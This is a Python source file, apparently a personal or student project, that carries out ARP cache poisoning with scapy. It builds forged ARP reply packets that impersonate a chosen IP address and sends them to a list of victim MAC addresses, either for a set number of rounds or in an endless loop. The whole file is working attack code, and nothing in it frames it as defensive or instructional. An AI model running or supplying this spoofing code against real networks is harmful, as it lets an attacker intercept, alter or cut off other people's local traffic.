from scapy.all import *
import logging
import time


def single_target_poison_arp(who_i_pretend_to_be_IP: str, my_MAC: str, victim_MAC: str):
    arp = ARP(op=2, psrc=who_i_pretend_to_be_IP, hwsrc=my_MAC)
    ether = Ether(src=my_MAC, dst=victim_MAC)
    forged_packet = ether / arp

    # the diff between sendp and srp=send recieve packet is that sendp does not wait for
    # response and i should use it in this case since i do not await response. Compared
    # to the discovery in which i actually want to get the info of who is in the network.
    sendp(forged_packet)


def poison_arp(
    victim_MAC: list[str],
    who_i_pretend_to_be_IP: str,
    my_MAC: str,
    num_rounds: int,
    transmission_delay_s: int = 1,
):
    """
    It should be noted that the transmission delaty is per transmission rount (one round
    is on arp op=2 message to every target not between individual targets)
    """
    if num_rounds == -1:
        while True:
            for v_MAC in victim_MAC:
                single_target_poison_arp(who_i_pretend_to_be_IP, my_MAC, v_MAC)
            time.sleep(transmission_delay_s)
    else:
        while num_rounds > 0:
            for v_MAC in victim_MAC:
                single_target_poison_arp(who_i_pretend_to_be_IP, my_MAC, v_MAC)
            num_rounds -= 1
            time.sleep(transmission_delay_s)


def arp_attack(arp_conf):
    logger = logging.getLogger(__name__)

    logger.info(f"Starting ARP poisoning with config: {arp_conf}")
    poison_arp(
        arp_conf["victim_MAC"],
        arp_conf["who_i_pretend_to_be_IP"],
        arp_conf["my_MAC"],
        arp_conf["num_rounds"],
        arp_conf["transmission_delay"],
    )
    logger.info("Finished ARP poisoning")
